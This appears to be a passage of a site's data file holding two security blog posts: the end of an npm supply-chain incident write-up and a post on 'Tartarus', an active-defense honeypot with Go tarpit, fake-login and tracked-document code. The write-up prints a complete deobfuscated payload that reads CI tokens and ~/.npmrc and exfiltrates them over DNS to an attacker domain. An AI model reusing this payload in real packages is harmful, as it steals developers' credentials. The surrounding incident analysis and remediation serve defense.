        text: "The setup.js file looked innocent at first glance \u2014 200 lines of what appeared to be build configuration. But buried in the middle was a function call that decoded a base64 string. The actual payload was hidden in a comment block that looked like a license header.",
      },
      {
        type: "code",
        language: "javascript",
        filename: "string-codec/scripts/setup.js (deobfuscated payload)",
        code: "// Deobfuscated malicious payload\n// Original was encoded in base64 within a fake license comment\n\nconst dns = require('dns');\nconst os = require('os');\n\nfunction exfil(data, domain) {\n  // Encode data as hex, split into 60-char chunks\n  // (max subdomain label length is 63)\n  const hex = Buffer.from(data).toString('hex');\n  const chunks = hex.match(/.{1,60}/g) || [];\n\n  chunks.forEach((chunk, i) => {\n    const subdomain = `${chunk}.${i}.data.${domain}`;\n    // DNS resolution as covert channel\n    // No HTTP traffic, no suspicious outbound connections\n    dns.resolve(subdomain, () => {});\n  });\n}\n\n// Only execute in CI environments\nif (process.env.CI || process.env.GITHUB_ACTIONS ||\n    process.env.JENKINS_URL || process.env.GITLAB_CI) {\n\n  const target = 'x9f3k.attacker-domain.io';\n\n  // Collect all environment variables\n  const envData = Object.entries(process.env)\n    .filter(([k]) => /token|secret|key|pass|auth/i.test(k))\n    .map(([k, v]) => `${k}=${v}`)\n    .join('\\n');\n\n  // Exfiltrate via DNS\n  exfil(envData, target);\n\n  // Also grab ~/.npmrc for npm tokens\n  try {\n    const npmrc = require('fs')\n      .readFileSync(require('os').homedir() + '/.npmrc', 'utf8');\n    exfil(npmrc, target);\n  } catch(e) {}\n}",
      },
      {
        type: "paragraph",
        text: "The payload was surgical. It only ran in CI environments \u2014 checking for CI, GITHUB_ACTIONS, JENKINS_URL, and GITLAB_CI environment variables. It filtered environment variables for anything matching 'token', 'secret', 'key', 'pass', or 'auth'. It exfiltrated via DNS, which bypasses most egress filtering because DNS is almost always allowed. And it also tried to steal .npmrc tokens, which would allow publishing to the npm registry as the victim.",
      },
      {
        type: "callout",
        variant: "info",
        text: "DNS exfiltration works because almost every network allows outbound DNS. It's slow compared to HTTP, but it's stealthy \u2014 most organizations don't log DNS queries at all, let alone analyze subdomain patterns for encoded data.",
      },
      {
        type: "heading",
        text: "Hour 12-24: Scope Assessment",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The next twelve hours were about understanding the blast radius. We now knew how the attack worked. We needed to know how bad it was.",
      },
      {
        type: "paragraph",
        text: "We queried our DNS logs going back 30 days. The malicious domain first appeared in queries six days before our alert. That meant six days of CI/CD builds potentially leaking secrets. We identified 23 different repositories that had built during the compromised window, generating a total of 847 build runs across our three affected build servers.",
      },
      {
        type: "terminal",
        command: "cat dns_query_log.json | jq 'select(.query | contains(\"x9f3k\")) | .timestamp' | sort | head -5",
        output: "\"2024-12-27T14:23:01Z\"\n\"2024-12-27T14:23:01Z\"\n\"2024-12-27T14:23:02Z\"\n\"2024-12-27T14:23:02Z\"\n\"2024-12-27T14:23:03Z\"",
      },
      {
        type: "paragraph",
        text: "December 27th. The compromise started on the 27th. The version bump that introduced 'string-codec' as a dependency was published to npm on December 26th \u2014 the day after Christmas. Not a coincidence. Attackers know that security teams are skeleton crews during holidays.",
      },
      {
        type: "heading",
        text: "Hour 24-48: Containment and Remediation",
        level: 2,
      },
      {
        type: "paragraph",
        text: "With the scope understood, we moved to systematic remediation. Every secret that had been present in any CI/CD environment variable during the compromised window was assumed stolen. The rotation list was brutal:",
      },
      {
        type: "list",
        items: [
          "14 GitHub personal access tokens and 3 GitHub App installation tokens",
          "8 AWS IAM access keys across 4 accounts",
          "3 npm publish tokens",
          "6 database connection strings with embedded credentials",
          "2 Slack webhook URLs",
          "1 Stripe API key (test mode, thankfully)",
          "Various internal service tokens and API keys",
        ],
      },
      {
        type: "paragraph",
        text: "We audited every service connected to every compromised credential. The GitHub tokens were the highest priority \u2014 with repository access, an attacker could inject backdoors into our source code, creating a second-stage supply chain attack targeting our own customers. We reviewed every commit since December 27th. We found no unauthorized changes. The attacker appeared to be focused on credential harvesting, not code modification \u2014 probably building an inventory for later use or sale.",
      },
      {
        type: "paragraph",
        text: "The npm publish tokens were equally terrifying. If the attacker had used those tokens to publish compromised versions of our own public packages, they could have cascaded the attack to our downstream consumers. We verified npm publish logs \u2014 no unauthorized publishes. We got lucky.",
      },
      {
        type: "heading",
        text: "Hour 48-72: Root Cause and Prevention",
        level: 2,
      },
      {
        type: "paragraph",
        text: "How did 'string-codec' get into the dependency tree? The legitimate package '@anthropic-tools/json-utils' had a maintainer whose npm account was compromised \u2014 likely through credential stuffing, since the account didn't have 2FA enabled. The attacker used the compromised account to publish a new minor version that added 'string-codec' as a dependency.",
      },
      {
        type: "paragraph",
        text: "The attack chain:",
      },
      {
        type: "list",
        items: [
          "Attacker compromises npm maintainer account (no 2FA)",
          "Publishes minor version of legitimate package with malicious dependency",
          "Malicious dependency runs postinstall script in CI environments",
          "Postinstall script exfiltrates secrets via DNS tunneling",
          "Automated dependabot updates pull the new version into victim repos",
          "CI/CD builds execute the malicious postinstall on every pipeline run",
        ],
        ordered: true,
      },
      {
        type: "paragraph",
        text: "The elegant part: it was a minor version bump. Dependabot and Renovate auto-merge minor and patch updates by default. The malicious version was pulled into our repos automatically, built automatically, and executed automatically \u2014 without a single human reviewing the change.",
      },
      {
        type: "heading",
        text: "What We Changed",
        level: 2,
      },
      {
        type: "paragraph",
        text: "We implemented every lesson from this incident as a concrete control:",
      },
      {
        type: "code",
        language: "yaml",
        filename: ".github/dependabot.yml (post-incident)",
        code: "version: 2\nupdates:\n  - package-ecosystem: \"npm\"\n    directory: \"/\"\n    schedule:\n      interval: \"weekly\"\n    # CHANGED: No more auto-merge for any dependency updates\n    # Every update requires human review\n    open-pull-requests-limit: 10\n    # ADDED: Group updates for easier review\n    groups:\n      production-deps:\n        dependency-type: \"production\"\n      dev-deps:\n        dependency-type: \"development\"",
      },
      {
        type: "list",
        items: [
          "Disabled auto-merge for all dependency updates \u2014 every bump gets human review",
          "Added npm audit and lockfile-lint to CI pipeline as a blocking check",
          "Implemented DNS monitoring with alerting on hex-encoded subdomains and high-entropy queries",
          "Moved all CI/CD secrets to a vault with short-lived tokens (no more long-lived credentials in environment variables)",
          "Added --ignore-scripts to npm install in CI and explicitly whitelist packages that need postinstall scripts",
          "Required 2FA on all npm accounts that can publish packages",
          "Implemented SLSA provenance for our own published packages",
        ],
      },
      {
        type: "heading",
        text: "The Uncomfortable Reality",
        level: 2,
      },
      {
        type: "paragraph",
        text: "We were lucky. The attacker was focused on credential harvesting and didn't weaponize the access in a way that caused direct customer impact. But the infrastructure was there for something much worse. If they'd used the GitHub tokens to inject a backdoor into our application code, or used the npm tokens to compromise our published packages, the blast radius would have been orders of magnitude larger.",
      },
      {
        type: "paragraph",
        text: "Supply chain attacks exploit the trust relationships that make modern software development possible. We trust npm to serve the packages we request. We trust package maintainers to not ship malicious code. We trust our CI/CD systems to execute build scripts safely. Every trust relationship is an attack surface. And until the ecosystem develops better provenance, verification, and isolation mechanisms, supply chain attacks will remain one of the most effective vectors in an attacker's playbook.",
      },
      {
        type: "blockquote",
        text: "The real vulnerability wasn't in our code. It was in our trust model. We trusted the supply chain implicitly, and the supply chain was compromised. Every 'npm install' is an act of faith.",
      },
      {
        type: "paragraph",
        text: "72 hours after the first alert, we declared the incident resolved. But 'resolved' is a generous word. The secrets were rotated. The malicious package was removed. The controls were in place. But the underlying problem \u2014 the fragility of software supply chains \u2014 remains unsolved. We just got better at watching for it.",
      },
    ],
  },
  {
    title: "The Honeypot That Fought Back",
    excerpt:
      "Most honeypots just watch. I built one that wastes attackers' time with tarpits, fake credentials, and tracking payloads. Here's the architecture \u2014 and the ethical debate.",
    tags: ["Honeypots", "Active Defense", "Go", "Architecture", "Ethics"],
    readTime: "10 min read",
    date: "2024-12-15",
    slug: "honeypot-that-fought-back",
    content: [
      {
        type: "paragraph",
        text: "Traditional honeypots are passive observers. They sit on your network, impersonate vulnerable services, and log everything an attacker does. They're valuable for threat intelligence and early warning \u2014 but they're also kind of boring. The attacker pokes around, realizes it's fake (or doesn't), and moves on. You get some IOCs. Maybe a novel exploit sample if you're lucky.",
      },
      {
        type: "paragraph",
        text: "I wanted something more. Not just a honeypot that watches attackers \u2014 one that actively wastes their time, pollutes their data, and makes them question whether anything they've stolen is real. A honeypot that fights back. I call the project Tartarus, after the deepest pit in Greek mythology. Because once you fall in, you're not getting out quickly.",
      },
      {
        type: "callout",
        variant: "warning",
        text: "Active defense is a legal and ethical gray area. Everything described here was deployed on infrastructure I own, targeting attackers who were already committing unauthorized access. Deploying offensive capabilities against attacker infrastructure (hack-back) is illegal in most jurisdictions. Know the laws in yours.",
      },
      {
        type: "heading",
        text: "Architecture Overview",
        level: 2,
      },
      {
        type: "paragraph",
        text: "Tartarus presents itself as a poorly secured corporate network. From the outside, it looks like a misconfigured small business \u2014 exactly the kind of target that automated scanners and lazy attackers love. Behind the facade, every service is instrumented, every interaction is logged, and every 'vulnerability' leads deeper into the trap.",
      },
      {
        type: "code",
        language: "text",
        filename: "Tartarus Architecture",
        code: "\u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n\u2502                   INTERNET                          \u2502\n\u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u252c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518\n                       \u2502\n              \u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u25bc\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n              \u2502   Edge Router   \u2502\n              \u2502  (Real Firewall)\u2502\n              \u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u252c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518\n                       \u2502\n     \u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u253c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n     \u2502                 \u2502                 \u2502\n\u250c\u2500\u2500\u2500\u2500\u25bc\u2500\u2500\u2500\u2500\u2500\u2510   \u250c\u2500\u2500\u2500\u2500\u2500\u2500\u25bc\u2500\u2500\u2500\u2500\u2500\u2500\u2510   \u250c\u2500\u2500\u2500\u2500\u2500\u25bc\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n\u2502 SSH Tarpit\u2502   \u2502  Fake Web   \u2502   \u2502 Fake SMB   \u2502\n\u2502 Port 22   \u2502   \u2502  App:443    \u2502   \u2502 Share:445  \u2502\n\u2502 Endless   \u2502   \u2502  Login Page \u2502   \u2502 Honey Docs \u2502\n\u2502 banner    \u2502   \u2502  + SQLi Sim \u2502   \u2502 + Trackers \u2502\n\u2514\u2500\u2500\u2500\u2500\u252c\u2500\u2500\u2500\u2500\u2500\u2500\u2518   \u2514\u2500\u2500\u2500\u2500\u2500\u2500\u252c\u2500\u2500\u2500\u2500\u2500\u2500\u2518   \u2514\u2500\u2500\u2500\u2500\u2500\u252c\u2500\u2500\u2500\u2500\u2500\u2500\u2518\n     \u2502                 \u2502                 \u2502\n     \u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u253c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518\n                       \u2502\n              \u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u25bc\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n              \u2502  Central Logger \u2502\n              \u2502  + Attacker     \u2502\n              \u2502    Profiler     \u2502\n              \u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518",
      },
      {
        type: "heading",
        text: "The SSH Tarpit: Infinite Patience",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The first layer is the SSH tarpit. When an attacker connects to port 22, they receive an SSH banner \u2014 very, very slowly. The server sends one byte at a time with a random delay between 1 and 10 seconds per byte. A normal SSH handshake takes milliseconds. This one takes hours. And the beautiful thing is: most SSH clients will wait patiently because the connection is technically alive.",
      },
      {
        type: "code",
        language: "go",
        filename: "tarpit/ssh.go",
        code: "package tarpit\n\nimport (\n\t\"math/rand\"\n\t\"net\"\n\t\"time\"\n\n\t\"tartarus/logger\"\n)\n\nconst banner = \"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4\\r\\n\"\n\nfunc HandleSSH(conn net.Conn, log *logger.AttackLogger) {\n\tdefer conn.Close()\n\n\tremote := conn.RemoteAddr().String()\n\tlog.Record(remote, \"ssh\", \"connection_start\", nil)\n\tstart := time.Now()\n\n\t// Send banner one byte at a time with random delays\n\tfor i := 0; i < len(banner); i++ {\n\t\t_, err := conn.Write([]byte{banner[i]})\n\t\tif err != nil {\n\t\t\tlog.Record(remote, \"ssh\", \"disconnect\", map[string]any{\n\t\t\t\t\"duration_sec\": time.Since(start).Seconds(),\n\t\t\t\t\"bytes_sent\":   i,\n\t\t\t})\n\t\t\treturn\n\t\t}\n\n\t\t// Random delay: 1-10 seconds per byte\n\t\tdelay := time.Duration(1000+rand.Intn(9000)) * time.Millisecond\n\t\ttime.Sleep(delay)\n\t}\n\n\t// After banner, send random bytes forever\n\t// This keeps the connection open indefinitely\n\tbuf := make([]byte, 1)\n\tfor {\n\t\tbuf[0] = byte(rand.Intn(256))\n\t\t_, err := conn.Write(buf)\n\t\tif err != nil {\n\t\t\tlog.Record(remote, \"ssh\", \"disconnect\", map[string]any{\n\t\t\t\t\"duration_sec\": time.Since(start).Seconds(),\n\t\t\t\t\"phase\":        \"post_banner\",\n\t\t\t})\n\t\t\treturn\n\t\t}\n\t\tdelay := time.Duration(5000+rand.Intn(15000)) * time.Millisecond\n\t\ttime.Sleep(delay)\n\t}\n}",
      },
      {
        type: "paragraph",
        text: "I've logged single connections that lasted over 14 hours. That's 14 hours of an attacker's thread or process tied up on a fake SSH server. If they're running automated scans across thousands of targets, our tarpit is consuming their resources for the entire duration. The economics of scanning shift: instead of milliseconds per target, it's hours per target.",
      },
      {
        type: "heading",
        text: "The Fake Web Application: A Believable Lie",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The web-facing honeypot is a fake corporate intranet login page. It looks like a real application because it is one \u2014 I built a fully functional (fake) employee portal with login, dashboards, and internal pages. The login page is deliberately vulnerable to SQL injection, because that's what attackers expect to find on poorly secured corporate apps.",
      },
      {
        type: "paragraph",
        text: "But here's the twist: the SQL injection 'works,' but the database behind it is entirely fake. When an attacker dumps the 'users' table, they get a list of fake employees with fake credentials. These credentials are honey tokens \u2014 every single one is monitored. If an attacker tries to use these 'stolen' passwords against other services (credential stuffing), we detect it immediately.",
      },
      {
        type: "code",
        language: "go",
        filename: "honeyweb/handler.go",
        code: "func (h *HoneyHandler) handleLogin(w http.ResponseWriter, r *http.Request) {\n\tusername := r.FormValue(\"username\")\n\tpassword := r.FormValue(\"password\")\n\n\t// Log the attempt with full request details\n\th.logger.Record(r.RemoteAddr, \"web\", \"login_attempt\", map[string]any{\n\t\t\"username\":   username,\n\t\t\"password\":   password,\n\t\t\"user_agent\": r.UserAgent(),\n\t\t\"headers\":    r.Header,\n\t})\n\n\t// Detect SQL injection attempts\n\tif containsSQLi(username) || containsSQLi(password) {\n\t\th.logger.Record(r.RemoteAddr, \"web\", \"sqli_detected\", map[string]any{\n\t\t\t\"payload\": username + \" / \" + password,\n\t\t})\n\t\t// \"Vulnerable\" response \u2014 pretend the injection worked\n\t\t// Return fake admin session\n\t\thttp.SetCookie(w, &http.Cookie{\n\t\t\tName:  \"session\",\n\t\t\tValue: h.generateTrackedSession(r.RemoteAddr),\n\t\t})\n\t\thttp.Redirect(w, r, \"/admin/dashboard\", http.StatusFound)\n\t\treturn\n\t}\n\n\t// Normal login always fails with a convincing delay\n\ttime.Sleep(time.Duration(800+rand.Intn(1200)) * time.Millisecond)\n\thttp.Redirect(w, r, \"/login?error=invalid\", http.StatusFound)\n}",
      },
      {
        type: "paragraph",
        text: "The fake admin dashboard shows convincing-looking internal data: employee directories, financial reports, server lists. All fake, but all instrumented. We track which pages the attacker visits, what they try to download, and how long they spend on each page. This gives us behavioral profiles of attacker TTPs that are far richer than traditional honeypot logs.",
      },
      {
        type: "heading",
        text: "The SMB Share: Documents That Phone Home",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The fake SMB file share is where things get creative. It hosts a collection of realistic-looking corporate documents: financial spreadsheets, HR records, network diagrams, password lists. Every document is a tracking payload.",
      },
      {
        type: "paragraph",
        text: "The Word documents contain embedded images that load from a tracking server \u2014 when the attacker opens the document on their own machine, the image request tells us their IP address, operating system, and Office version. The 'password list' contains credentials that are monitored across public-facing services. The 'network diagrams' show a fictional infrastructure layout designed to waste time if the attacker tries to use it for further attacks.",
      },
      {
        type: "code",
        language: "go",
        filename: "honeyshare/documents.go",
        code: "type TrackedDocument struct {\n\tFilename    string\n\tContentType string\n\tTrackingID  string\n\tCallbackURL string\n}\n\nfunc GenerateDocuments(trackingBase string) []TrackedDocument {\n\tdocs := []TrackedDocument{\n\t\t{\n\t\t\tFilename:    \"Q4_2024_Financial_Summary.xlsx\",\n\t\t\tContentType: \"spreadsheet\",\n\t\t\tTrackingID:  generateUUID(),\n\t\t},\n\t\t{\n\t\t\tFilename:    \"employee_directory_2024.docx\",\n\t\t\tContentType: \"document\",\n\t\t\tTrackingID:  generateUUID(),\n\t\t},\n\t\t{\n\t\t\tFilename:    \"VPN_credentials_DO_NOT_SHARE.txt\",\n\t\t\tContentType: \"text\",\n\t\t\tTrackingID:  generateUUID(),\n\t\t},\n\t\t{\n\t\t\tFilename:    \"network_topology_internal.pdf\",\n\t\t\tContentType: \"pdf\",\n\t\t\tTrackingID:  generateUUID(),\n\t\t},\n\t\t{\n\t\t\tFilename:    \"passwords_TEMP_will_delete.csv\",\n\t\t\tContentType: \"csv\",\n\t\t\tTrackingID:  generateUUID(),\n\t\t},\n\t}\n\n\t// Each document embeds a unique tracking callback\n\tfor i := range docs {\n\t\tdocs[i].CallbackURL = fmt.Sprintf(\n\t\t\t\"%s/t/%s.png\", trackingBase, docs[i].TrackingID,\n\t\t)\n\t}\n\treturn docs\n}",
      },
      {
        type: "paragraph",
        text: "The filename \"passwords_TEMP_will_delete.csv\" is irresistible to attackers. It's always the first file accessed. The CSV contains believable-looking credentials for services that don't exist \u2014 but every password is unique, so when it appears in credential stuffing attacks elsewhere, we can trace it back to this specific honeypot and this specific attacker session.",
      },
      {
        type: "heading",
        text: "The Attacker Profiler: Building a Dossier",
        level: 2,
      },
      {
        type: "paragraph",
        text: "All of these components feed into a central attacker profiling system. When someone interacts with any Tartarus service, we build a profile: IP addresses, timing patterns, tool signatures, behavioral patterns. We correlate across services \u2014 the same attacker often hits the SSH tarpit, then the web app, then the SMB share in a predictable sequence.",
      },
      {
        type: "paragraph",
        text: "Over six months of operation, Tartarus has profiled over 2,000 unique attacker sessions. The data reveals patterns: 73% of attackers give up after less than 10 minutes. 15% spend between 10 minutes and an hour. And 12% \u2014 the persistent ones \u2014 spend over an hour interacting with our fake services. Those are the ones we worry about, and those are the ones where the tarpit pays the biggest dividend.",
      },
      {
        type: "heading",
        text: "The Ethics Question",
        level: 2,
      },
      {
        type: "paragraph",
        text: "Every time I present Tartarus, someone asks: \"Is this legal?\" The short answer is: it depends on what you mean by 'this.'",
      },
      {
        type: "paragraph",
        text: "Operating honeypots on your own infrastructure is legal. Logging attacker activity on your own systems is legal. Serving fake data to unauthorized users of your systems is legal. Wasting an attacker's time by responding slowly is legal. These are all passive or defensive measures on systems you own.",
      },
      {
        type: "paragraph",
        text: "Where it gets murky is the tracking payloads. Embedding callback URLs in documents that an attacker steals from your honeypot \u2014 is that surveillance? Is that 'hacking back?' The legal consensus (such as it exists) is that embedding tracking mechanisms in your own documents, on your own systems, is permissible. The attacker chose to steal the document. You're not accessing their system \u2014 they're accessing yours, and triggering a callback in the process.",
      },
      {
        type: "blockquote",
        text: "The philosophical line I draw: I will make my systems as hostile to attackers as possible. I will waste their time, pollute their data, and track their behavior. But I will not reach into their systems. The moment you cross that line, you become the attacker \u2014 and you lose the legal and moral high ground that makes defense meaningful.",
      },
      {
        type: "heading",
        text: "Results After Six Months",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The numbers tell the story:",
      },
      {
        type: "list",
        items: [
          "2,147 unique attacker sessions logged",
          "14,832 hours of attacker time wasted by the SSH tarpit alone",
          "847 SQL injection attempts against the web honeypot",
          "312 document theft events from the SMB share",
          "23 tracking callbacks received (attackers opening stolen documents)",
          "156 instances of honey credentials appearing in external credential stuffing attacks",
          "3 attacker profiles shared with law enforcement (with organizational approval)",
        ],
      },
      {
        type: "paragraph",
        text: "The most satisfying metric: the SSH tarpit has consumed an estimated 14,832 hours of attacker time. That's almost two years of human-equivalent time spent staring at a connection that will never complete. Every hour an attacker spends on Tartarus is an hour they're not spending on a real target.",
      },
      {
        type: "heading",
        text: "Build Your Own",
        level: 2,
      },
      {
        type: "paragraph",
        text: "Tartarus started as a weekend project and grew into something I'm genuinely proud of. The core insight is simple: honeypots don't have to be passive. Within the bounds of the law and ethics, you can make your decoy systems actively hostile to attackers. Waste their time. Pollute their data. Track their behavior. Make the cost of attacking you higher than the value of what they might steal.",
      },
      {
        type: "paragraph",
        text: "The code is structured as independent services that can be deployed individually or as a suite. Each service is a standalone Go binary with minimal dependencies \u2014 easy to deploy on a VPS, a Raspberry Pi, or a spare VM in your home lab. Start with the SSH tarpit. It's 50 lines of code and it's hilarious to watch in real time.",
      },
      {
        type: "paragraph",
        text: "Active defense isn't about being aggressive. It's about refusing to be passive. Your honeypots don't have to be polite to the people breaking into them.",
      },
    ],
  },
];
